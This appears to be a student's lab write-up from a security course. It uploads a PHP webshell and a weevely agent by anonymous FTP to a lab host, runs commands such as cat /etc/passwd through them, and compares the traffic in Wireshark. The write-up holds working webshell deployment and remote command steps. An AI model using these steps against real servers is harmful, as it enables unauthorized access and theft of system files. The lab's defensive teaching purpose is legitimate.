## Wireshark Capture of traditional webshell
* Target pippin with a traditional webshell (one without encryption or obfuscation). Capture a dump of /etc/passwd using Wireshark on your wg0 interface.
* In terminal:
```
cp /usr/share/webshells/php/simple-backdoor.php .
mv simple-backdoor.php phpbackdoor.php
ftp -i 10.0.5.25 
anonymous
(enter)
ftp> cd upload
ftp> put phpbackdoor.php
ls
exit
curl 'http://10.0.5.25/upload/simple-backdoor.php?cmd=cat+/etc/passwd'
```
### Deliverable 1
I did not get the desired output- 

![image](https://user-images.githubusercontent.com/90120192/200440387-e5872659-afe0-4aab-813b-dc102f1c1238.png)

## Weevely
### Deliverable 2. Investigate weevely (a tool in kali). Create a php agent that is uniquely named, upload the agent to pippin and carry on a session similar to the one shown in the screenshot. Provide a screenshot of your session
```
weevely generate password /home/champuser/gifford.php       
weevely http://10.0.5.25/upload/gifford.php password
id
whoami
```
![image](https://user-images.githubusercontent.com/90120192/200444814-63eb1875-97e6-46bb-aa93-bbd32d8eb62a.png)

### Deliverable 3. Provide a screenshot similar to the one below that displays the encoded tcp stream from a weevely dump of /etc/passwd. Make sure to use a capture filter of port 80, to limit traffic.
* Start new wireshark capture, port 80, wg0
* Still in weevely:
```
cat /etc/passwd
```
![image](https://user-images.githubusercontent.com/90120192/200446510-1afbfc0c-810b-460a-b0d3-0aa1dba840fb.png)
***
## Reflection:
Weevely was very easy to use, and I enjoyed the use of it in this lab. I also found some mistakes I made and managed to correct them!


